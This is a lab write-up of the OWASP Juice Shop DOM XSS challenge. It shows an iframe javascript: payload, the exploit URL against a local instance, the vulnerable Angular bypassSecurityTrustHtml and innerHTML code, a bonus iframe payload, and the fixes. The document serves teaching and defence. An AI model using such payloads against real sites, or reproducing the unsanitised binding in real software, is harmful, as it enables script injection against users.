# OWASP Juice Shop — DOM XSS

**Challenge:** DOM XSS  
**Difficulty:** ★★☆☆☆  
**Category:** Cross-Site Scripting (DOM-based)  
**Date Completed:** 11 December 2026  
**Status:** Solved

Related: **Bonus Payload** (same vulnerability, specific iframe required)

---

## Goal of the Challenge

Perform a DOM-based XSS attack using the payload:

```html
<iframe src="javascript:alert('xss')">
```

---

## Discovered Vulnerability

**DOM-based XSS** in the product search functionality.

The search term is taken from the URL (hash/query parameter) and written into the page **without proper sanitization**.

### Vulnerable code (from sources)

```js
// main.js / related chunk
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(t);
```

Later the value is bound via:

```js
ry('innerHTML', t.searchValue, Kw)
```

`bypassSecurityTrustHtml` explicitly tells Angular to **skip sanitization**.  
This allows arbitrary HTML (and `javascript:` URLs inside iframes) to be rendered.

---

## Exploitation Steps

### 1. Basic DOM XSS payload

Navigate to:

```
http://localhost:3000/#/search?q=<iframe src="javascript:alert('xss')">
```

or paste the payload directly into the search box.

The `alert('xss')` executes → challenge **DOM XSS** is solved.

### 2. Bonus Payload (SoundCloud)

The application also tracks whether a very specific payload was used:

```html
<iframe width="100%" height="166" scrolling="no" frameborder="no" allow="autoplay"
src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true"></iframe>
```

Using this exact payload solves the **Bonus Payload** challenge.

---

## HTTP / URL Analysis

```
GET /#/search?q=<iframe%20src%3D"javascript:alert('xss')">
```

- The payload lives in the **client-side** part of the URL (hash or query).
- No server-side reflection is required — pure DOM XSS.
- The value is read by Angular, passed through `bypassSecurityTrustHtml`, and written via `innerHTML`.

---

## Result of Exploitation

- JavaScript executes in the context of the application (`alert('xss')`).
- Challenge **DOM XSS** marked as solved.
- Using the SoundCloud iframe also solves **Bonus Payload**.

---

## Screenshots

### DOM XSS solved

![DOM XSS solved](01-dom-xss-solved.png)

### Bonus Payload (SoundCloud)

![Bonus Payload](02-bonus-payload.png)

### Source: bypassSecurityTrustHtml

![bypassSecurityTrustHtml](03-source-bypassSecurityTrustHtml.png)

### Source: innerHTML binding

![innerHTML](04-source-innerHTML.png)

---

## Prevention Methods

1. **Never call `bypassSecurityTrustHtml` / `bypassSecurityTrustScript` on user-controlled data.**
2. Prefer Angular’s default sanitization or text interpolation (`{{ value }}`).
3. If HTML is required, use a strict allow-list sanitizer.
4. Implement a strong **Content Security Policy** (CSP) that blocks `javascript:` URLs and unexpected iframes.
5. Treat all data coming from the URL (including the hash) as untrusted.

---

## Key Takeaways

- DOM XSS does not need a server-side reflection — the sink is in client-side JavaScript.
- `bypassSecurityTrustHtml` is a common and dangerous pattern in Angular apps.
- Even “simple” payloads like `<iframe src="javascript:...">` are enough when sanitization is disabled.
- Some challenges require an exact payload (Bonus Payload).

---

## References

- [OWASP Juice Shop – DOM XSS](https://pwning.owasp-juice.shop/companion-guide/latest/part2/xss.html)
- [OWASP – DOM Based XSS](https://owasp.org/www-community/attacks/DOM_Based_XSS)
- [Angular Security – DomSanitizer](https://angular.io/api/platform-browser/DomSanitizer)
